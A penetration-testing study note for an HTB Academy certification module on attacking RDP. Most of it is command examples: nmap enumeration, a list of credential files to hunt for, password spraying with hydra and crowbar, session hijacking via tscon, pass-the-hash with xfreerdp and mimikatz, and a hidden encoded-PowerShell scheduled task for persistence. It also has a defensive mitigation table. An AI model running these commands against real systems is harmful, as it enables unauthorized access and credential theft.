```markdown
---
tags:
  - cpts
  - penetration-testing
  - rdp-attacks
date: "{{DATE}}"
status: complete
difficulty: intermediate
---

# RDP (Remote Desktop Protocol) Attacks

> **🎯 Objective:** Understand and apply practical attack methodologies against RDP services.

---

## 📋 Overview

This document covers exploitation techniques against RDP services, focusing on practical attack methodologies from HTB Academy's "Attacking Common Services" module. RDP attacks can lead to unauthorized remote access, privilege escalation, session hijacking, and lateral movement.

> **Remote Desktop Protocol (RDP) is a proprietary protocol developed by Microsoft which provides a user with a graphical interface to connect to another computer over a network connection. Unfortunately, while RDP greatly facilitates remote administration of distributed IT systems, it also creates another gateway for attacks.**

---

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance
```bash
nmap -Pn -p3389 192.168.2.143
```

### Service-Specific Enumeration
```bash
nmap -Pn -sV -sC -p3389 192.168.2.143
nmap -p3389 --script rdp-ntlm-info 192.168.2.143
nmap -p3389 --script rdp-vuln-* 192.168.2.143
```

### High-Value Targets to Search For

| File/Artifact | Why It Matters |
|---|---|
| `creds.txt` / `credentials.xml` | Plaintext credentials |
| `backup.zip` / `*.bak` / `*.old` | Forgotten sensitive data |
| `KeePass (*.kdbx)` | Password database |
| `web.config` / `config.php` | DB connection strings |
| `groups.xml` / `services.xml` | GPP Password (cpassword) |
| `id_rsa` / `id_ed25519` | SSH private keys |
| `database.yml` / `.env` | Framework DB configs |
| `*.vpn` / `*.ovpn` | VPN profiles |
| `unattend.xml` / `sysprep.inf` | Windows unattend creds |
| `NTDS.dit` / `SAM` / `SYSTEM` | Domain hash extraction |

> [!TIP] Keyword Search Strategy
> Always grep for these keywords in downloaded files:
> ```text
> password | passwd | pwd | secret | token | key | credential
> conn | connect | auth | login | admin | root | backup
> ```

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| Default RDP port (3389) open | Unauthorized access possible | High |
| Weak authentication methods | Easy to brute force or spray | Medium |
| Self-signed certificates | Man-in-the-middle attacks possible | High |
| No NLA required | Immediate GUI access after login | Critical |

### Misconfiguration Checklist
- [ ] Default RDP port (3389) open
- [ ] Weak authentication methods (NTLM, no NLA)
- [ ] Self-signed certificates in use
- [ ] Non-standard ports not enforced

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: Password Spraying Attacks
```bash
crowbar -b rdp -s 192.168.220.142/32 -U users.txt -c 'password123'
hydra -L usernames.txt -p 'password123' 192.168.2.143 rdp
```

### Attack Vector 2: Session Hijacking
```cmd
query user
sc.exe create sessionhijack binpath= "cmd.exe /k tscon 2 /dest:rdp-tcp#13"
net start sessionhijack
```

### Attack Vector 3: Pass-the-Hash (PtH) Attacks
```bash
reg add HKLM\System\CurrentControlSet\Control\Lsa /t REG_DWORD /v DisableRestrictedAdmin /d 0x0 /f
xfreerdp /v:192.168.220.152 /u:lewen /pth:300FF5E89EF33F83A8146C10F5AB9BB9
```

---

## 🧠 Phase 4: Post-Exploitation

### Privilege Escalation Paths
```bash
tscon #{TARGET_SESSION_ID} /dest:#{OUR_SESSION_NAME}
psexec -s cmd.exe
tscon 2 /dest:rdp-tcp#13
sekurlsa::pth /user:lewen /domain:corp /ntlm:300FF5E89EF33F83A8146C10F5AB9BB9 /run:"mstsc /v:192.168.220.152"
```

### Persistence & Lateral Movement
```bash
# Create a scheduled task for persistence
schtasks /create /tn "PersistenceTask" /tr "cmd.exe /c powershell -nop -w hidden -enc <base64_encoded_payload>"
# Use RDP to move laterally
xfreerdp /v:192.168.220.153 /u:lewen /pth:HASH_VALUE
```

---

## 🗺️ Exam Mental Model

```text
Service Discovery → Authentication Attacks → Session Exploitation → Privilege Escalation → Lateral Movement
```

> [!SUCCESS] RDP Rule of Thumb
> Always check for default credentials and weak authentication methods.

---

## 🛡️ Defensive Perspective

| Attack | Detection | Mitigation |
|---|---|---|
| Default port scanning | Nmap scans on 3389 | Use non-standard ports, restrict access to authorized IPs |
| Password spraying attempts | Failed login logs | Implement strong password policies and account lockouts |
| Session hijacking | Active session enumeration | Monitor for unusual RDP sessions and enforce least privilege |
| Pass-the-Hash attacks | NT hash extraction | Enable NLA, disable restricted admin mode |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. Default RDP port (3389) is a common target for attackers.
> 2. Weak authentication methods can be exploited via password spraying and pass-the-hash attacks.
> 3. Session hijacking requires local admin privileges but can grant immediate access to another user's session.

---

## 🔗 Related Topics

- [[smb-attacks]]
- [[sql-attacks]]
- [[pass-the-hash]]
- [[active-directory-attacks]]
- [[kerberoasting]]

---

## 🧪 Practice

- [ ] HTB Room: RDP Attacks
- [ ] CTF Challenge: Password Spraying
- [ ] Reproduce exploit manually without tools
```